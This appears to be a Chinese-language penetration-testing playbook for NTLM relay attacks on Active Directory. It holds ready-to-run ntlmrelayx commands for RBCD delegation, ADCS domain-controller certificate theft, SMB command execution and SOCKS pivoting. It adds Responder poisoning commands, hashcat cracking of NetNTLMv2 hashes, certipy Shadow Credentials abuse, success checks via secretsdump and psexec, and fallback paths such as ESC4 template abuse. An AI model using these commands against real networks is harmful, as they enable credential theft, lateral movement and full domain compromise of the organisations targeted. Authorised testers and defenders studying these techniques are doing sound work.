# 中继配置与目标

## 中继目标选择

| 目标 | 协议 | 得到什么 | 前提 |
| --- | --- | --- | --- |
| SMB | 445 | 文件/服务控制、后续横向 | 未强制签名 |
| LDAP | 389/636 | 目录写权限、RBCD、Shadow Credentials | 未强制签名 |
| ADCS HTTP | 80/443 | 机器/用户证书 → 域控 | Web 注册开放、无 EPA |
| MSSQL | 1433 | SQL 执行 | 未强制签名 |
| HTTP（应用） | 80/443 | 应用身份 | 应用信任 NTLM |

## ntlmrelayx 常用模式

```bash
# 中继到 LDAP，并配置 RBCD
impacket-ntlmrelayx -t ldap://DC --delegate-access -smb2support

# 中继到 ADCS Web 注册
impacket-ntlmrelayx -t http://CA/certsrv/certfnsh.asp -smb2support --adcs --template DomainController

# 中继到 SMB 并执行命令
impacket-ntlmrelayx -t smb://TARGET -smb2support -c "whoami"

# SOCKS 模式（拿到会话后横向）
impacket-ntlmrelayx -t smb://TARGET -socks -smb2support
```

## Responder 与 LLMNR/NBT-NS

```bash
# 只监听，不主动应答（配合中继）
responder -I IFACE -A
# 主动投毒（收集 NetNTLMv2 并中继）
responder -I IFACE -wv
```

- LLMNR / NBT-NS / mDNS 可被投毒
- WPAD 可配合 DNS 投毒
- 收集到的 NetNTLMv2 可离线爆破（`hashcat -m 5600`），但中继不需要破解

## Shadow Credentials

对目标有 `GenericWrite` 时，写 `msDS-KeyCredentialLink` 拿 PKINIT 证书：

```bash
certipy shadow auto -u USER@DOMAIN -p PASSWORD -account TARGET
```

## 判定

- LDAP 写入成功：查 `msDS-AllowedToActOnBehalfOfOtherIdentity` 已存在
- ADCS：`certipy auth -pfx ...` 取到 TGT
- SMB：`secretsdump` / `psexec` 成功
- 失败记录：目标签名状态、EPA、中继端错误码

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 目标强制签名 | 换 LDAP/ADCS 目标 |
| LDAP 拒绝 | 试 LDAPS；检查通道绑定 |
| ADCS 403 | 模板权限/审批；转 ESC4 改模板 |
| 中继成功但身份无权限 | 记录可写对象，转 ACL 路径 |
